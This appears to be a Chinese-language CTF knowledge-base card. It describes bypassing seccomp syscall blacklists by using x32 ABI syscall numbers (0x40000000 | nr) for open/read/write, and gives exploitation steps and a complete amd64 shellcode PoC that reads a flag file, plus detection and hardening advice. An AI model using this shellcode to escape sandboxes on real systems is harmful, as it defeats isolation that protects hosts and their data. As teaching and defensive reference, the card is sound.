---
id: binary-pwn-sandbox-escape-orw-x32-abi-syscall-bit-bypass
title: ORW 借 x32 ABI 绕过 syscall 黑名单：open/read/write 调用号加 0x40000000，过滤器只比对 64 位编号时直接放行
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: orw-x32-abi-syscall-bit-bypass
tags:
- binary
- pwn
- shellcode
- orw
- seccomp
- sandbox-escape
- x32
- abi
- linux
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1149
  verified_at: '2026-12-13T11:27:42+08:00'
  notes: 已对照原文全文与13张图片核对；x32调用号加0x40000000的shellcode、32位指针与迁栈要求、图04黑名单放行高位编号、图05另一过滤器显式KILL A>=0x40000000的分界均一致；原文该例未展示运行输出，confidence保持medium，未本地复现
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-orw-x32-abi-syscall-bit-bypass/
draft: false
kb_aliases:
- x32 ABI 绕过 seccomp
- syscall 号加 0x40000000
- __X32_SYSCALL_BIT
- x32 ORW
- 0x40000002 open
- 64 位 syscall 黑名单绕过
---

## 一句话结论

当 seccomp 过滤器只按 64 位系统调用号（open=2、read=0、write=1 等）做黑/白名单、既没有拒绝 `sys_number >= 0x40000000` 也没有屏蔽 `__X32_SYSCALL_BIT` 时，可把 shellcode 里的调用号改成 x32 ABI 编号（`0x40000000 | nr`，如 open=0x40000002、read=0x40000000、write=0x40000001）继续执行 ORW；过滤器看到的是未匹配的陌生编号而放行，内核按 x32 实现完成同样的 open/read/write。

## 原理

- **x32 ABI 的调用号约定**：Linux x86-64 内核支持 x32 ABI（ILP32，64 位寄存器/指令、32 位指针）。x32 系统调用号在普通编号上置位 `__X32_SYSCALL_BIT = 0x40000000`（头文件 `asm/unistd.h` 定义，`asm/unistd_x32.h` 中 `__NR_read = __X32_SYSCALL_BIT + 0`、`__NR_open = +2`、`__NR_write = +1`）。因此 `rax=0x40000002` 的 `syscall` 进入的是 x32 open，而不是被过滤器盯着的 64 位 open(2)。
- **过滤粒度盲区**：seccomp BPF 常见写法是逐条比较 `sys_number == 2/0/1/257...`。若过滤器没有额外的 `if (A >= 0x40000000) return KILL`，也没有对 `arch` 或调用号掩码做校验，这些带高位标志的编号不命中任何黑名单规则，按默认动作（多为 ALLOW）放行——这与只禁 64 位 open 而放行 i386 open=5 的 arch 盲区同源。
- **指针必须是 32 位可表示**：x32 下寄存器仍为 64 位，但指针语义按 32 位解析。shellcode 里 `push "flag"` 得到的栈地址通常在高地址（0x7fff...），x32 调用会截断/无法访问；原文先把栈迁移到可读写且 32 位可表示的地址（`lea rax,[rip]; add rax,0x200; mov rsp,rax`，或先 `mmap` 一段低地址内存），再构造路径与缓冲区。
- **示例调用序列**（原文 shellcode）：`push "flag"; rdi=rsp; rsi=0; rax=0x40000002; syscall` 打开文件；`rdi=fd; rsi=rsp+0x100; rdx=0x40; rax=0x40000000; syscall` 读入；`mov edi,2; rax=0x40000001; syscall` 输出（原文写 fd 2/错误输出，实际按题目可输出到 1 或 socket）。
- **为什么成立**：seccomp 在系统调用入口按 `syscall_get_nr()` 的数值过滤，x32 位让同一能力拥有一个过滤器不认识的新编号；只要策略按"列举 64 位编号"而不是"按能力/掩码"设计，就会漏掉 x32 入口。
- **边界**：内核需启用 `CONFIG_X86_X32`；过滤器若显式 KILL `A >= 0x40000000`（原文给出的另一个挑战 seccomp dump 正是这种写法）、比较 `arch` 为 `AUDIT_ARCH_X86_64` 并拒绝 x32 标志、或把 x32 编号也列入黑名单，则失效；路径/缓冲区地址超过 32 位会出错；原文该例未展示运行输出，使用前需按目标内核与过滤器复核。

## 触发条件

- 可执行用户 shellcode，flag 路径已知且可读。
- 64 位 `open`（或 `openat`）等调用被 seccomp 黑名单拦截，且过滤器只比较 64 位编号、未阻止 `sys_number >= 0x40000000`。
- 内核支持 x32 ABI（多数发行版内核开启；可用 `grep CONFIG_X86_X32 /boot/config-$(uname -r)` 确认）。
- 能把栈/缓冲区放在 32 位可表示的低地址，或通过 `mmap`/`lea` 迁移栈；输出 fd 可用。

## 利用步骤

1. `seccomp-tools dump ./target` 查看 BPF：确认被禁的是 64 位 `open`(2)/`openat`(257) 等，且没有 `if (A >= 0x40000000) goto KILL` 之类的 x32 拦截（有则本手法失效，改用 openat2/i386 兼容模式等）。
2. 把栈或工作缓冲区迁移到 32 位可表示地址：`lea rax,[rip]; add rax,0x200; mov rsp,rax`，或用 64 位 `mmap` 申请低地址 RWX/RW 页。
3. 构造 x32 open：`push "flag"; mov rdi,rsp; xor rsi,rsi; mov rax,0x40000002; syscall`，保存返回 fd。
4. 构造 x32 read：`mov rdi,fd; mov rsi,buf; mov rdx,0x40; mov rax,0x40000000; syscall`。
5. 构造 x32 write：`mov edi,<输出 fd>; mov rsi,buf; mov rdx,0x40; mov rax,0x40000001; syscall`，输出 flag。
6. 发送 shellcode，若失败核对：栈地址是否超 32 位、x32 内核支持、过滤器是否实际阻止了 0x40000000 段编号。

## PoC

```asm
; 原文 x32 ORW shellcode（amd64 汇编，syscall 号带 0x40000000）
lea rax, [rip]
add rax, 0x200          ; 迁移栈到 32 位可表示地址
mov rsp, rax

mov eax, 0x67616c66     ; "flag"
push rax
mov rdi, rsp
xor rsi, rsi
mov rax, 0x40000002     ; x32 open
syscall

mov rdi, rax            ; fd
mov rax, rsp
add rax, 0x100
mov rsi, rax
mov rdx, 0x40
mov rax, 0x40000000     ; x32 read
syscall

mov edi, 2              ; 原文输出到 fd 2；按题目改为 1 或 socket fd
mov rax, 0x40000001     ; x32 write
syscall
```

```text
对照：过滤器若写成 if (A >= 0x40000000) goto KILL，则 x32 被整体拒绝；
若只写 if (A == 2) KILL / if (A == 0) KILL / if (A == 1) KILL，则 0x40000002/0x40000000/0x40000001 不命中，默认 ALLOW。
```

说明：原文给出该 shellcode 与对应 seccomp dump，但未展示执行 flag 的截图；本卡未实际复现，confidence 定为 medium。

## 变体与关联

- **同族 ABI 盲区**：i386 兼容模式用 `retf/retfq` 切 CS=0x23 执行 `int 0x80` 的 i386 open/read/write，见 [[binary-pwn-sandbox-escape-orw-missing-open-openat-retfq-i386-open]]；x32 与 i386 的差别是无需切模式、调用号置 0x40000000 位。
- **按编号碰撞的白名单**：i386 open=5 命中 64 位 fstat=5 的白名单，见 [[binary-pwn-sandbox-escape-read-mmap-fstat-retf-i386-open-bruteforce]]。
- **打开/读取/输出替代**：open 被封可用 [[binary-pwn-sandbox-escape-seccomp-openat2-pipe-splice]]（openat2+pipe/splice）；read 被封用 [[binary-pwn-sandbox-escape-orw-missing-read-sendfile-preadv-mmap]]；write 被封用 [[binary-pwn-sandbox-escape-orw-missing-write-writev-pwritev]]。
- **变体**：x32 版本不仅适用于 open/read/write，`execve`、`openat`、`mmap` 等同样可以加 0x40000000 位尝试绕过对应黑名单；若 x32 被 `A >= 0x40000000` 拦截，可回退到 i386 兼容模式或 openat2。
- **边界**：内核未开 x32、过滤器比较 arch/掩码、指针超 32 位、输出 fd 不可用时失效。

## 检测与防御

- **seccomp 策略**：不要只列举 64 位编号；在 BPF 开头统一拒绝 `sys_number >= 0x40000000`（或显式把 `__X32_SYSCALL_BIT` 掩掉后按低 31 位比较），并比较 `arch == AUDIT_ARCH_X86_64`。
- **内核/运行环境**：不需要 x32 时关闭 `CONFIG_X86_X32`；用白名单只放行精确调用号（x86-64 与可能用到的兼容 ABI 一起评估）。
- **检测**：shellcode/审计中出现 0x40000000 段系统调用号、`mov rax, 0x4000000x`、`lea rsp` 迁栈后立即 `syscall` 的组合；seccomp 日志出现高位编号调用；容器运行时（runc/seccomp 默认策略）若未屏蔽 x32 位，可作为加固检查项。
- **注意**：只禁 64 位 open 而不处理 x32/i386 等价调用，等于没禁打开文件。
